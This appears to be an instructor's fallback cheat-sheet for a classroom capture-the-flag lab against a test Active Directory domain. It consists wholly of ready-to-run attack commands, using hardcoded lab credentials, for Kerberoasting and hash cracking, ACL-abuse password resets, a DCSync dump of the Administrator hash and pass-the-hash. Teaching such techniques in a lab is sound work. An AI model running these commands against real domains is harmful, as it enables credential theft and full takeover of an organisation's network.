# DARTH OBLIVION — Live Presentation Manual Fallback Cheat-Sheet

If an automated script fails or you need to demonstrate manual command execution to the classroom, run these exact verified commands.

---

### Stage 6: BloodHound Recon & SYSVOL Enumeration (Flag 6)
```bash
# 1. BloodHound domain collection
bloodhound-python -u domain-user -p 'OblivionMember#2026' -d oblivion.local -ns 10.77.114.10 -c All

# 2. Extract Flag 6 from Netlogon share
smbclient //10.77.114.10/netlogon -U 'domain-user%OblivionMember#2026' -c 'get flag6.txt; exit' && cat flag6.txt
```

---

### Stage 7: Kerberoasting `svc-sql` SPN (Flag 7)
```bash
# 1. Request Kerberos TGS ticket for MSSQLSvc
impacket-GetUserSPNs oblivion.local/domain-user:OblivionMember#2026 -dc-ip 10.77.114.10 -request-user svc-sql -outputfile svc-sql.hash

# 2. Crack ticket (Password: Winter2025!)
hashcat -m 13100 svc-sql.hash /usr/share/wordlists/rockyou.txt

# 3. Mount sql-backup share for Flag 7
smbclient //10.77.114.10/sql-backup -U 'svc-sql%Winter2025!' -c 'get flag7.txt; exit' && cat flag7.txt
```

---

### Stage 8: ACL Abuse #1 — Helpdesk-L1 Password Reset (Flag 8)
```bash
# 1. Helpdesk-L1 resets svc-backup-agent password via RPC
rpcclient -U 'domain-user%OblivionMember#2026' 10.77.114.10 -c "setuserinfo2 svc-backup-agent 24 'OblivionNewBackup#2026'"

# 2. Access backup share for Flag 8
smbclient //10.77.114.10/backup -U 'svc-backup-agent%OblivionNewBackup#2026' -c 'get flag8.txt; exit' && cat flag8.txt
```

---

### Stage 9: ACL Abuse #2 — SQL-Admins GenericAll Reset (Flag 9)
```bash
# 1. SQL-Admins resets Tier-0 svc-dcsync-agent password via RPC
rpcclient -U 'svc-sql%Winter2025!' 10.77.114.10 -c "setuserinfo2 svc-dcsync-agent 24 'OblivionNewDCSync#2026'"

# 2. Access tier0-staging share for Flag 9
smbclient //10.77.114.10/tier0-staging -U 'svc-dcsync-agent%OblivionNewDCSync#2026' -c 'get flag9.txt; exit' && cat flag9.txt
```

---

### Stage 10: DCSync DRSUAPI Replication & Pass-the-Hash (Flag 10)
```bash
# 1. Perform DCSync to dump Administrator NTLM hash
impacket-secretsdump -just-dc-user Administrator oblivion.local/svc-dcsync-agent:OblivionNewDCSync#2026@10.77.114.10

# 2. Pass-the-Hash (NTLM: 8d75e06775e042b1c944d2dc018f12ad) to capture Flag 10
smbclient //10.77.114.10/admin$ -U 'Administrator' --pw-nt-hash '8d75e06775e042b1c944d2dc018f12ad' -c 'get flag10.txt; exit' && cat flag10.txt
```
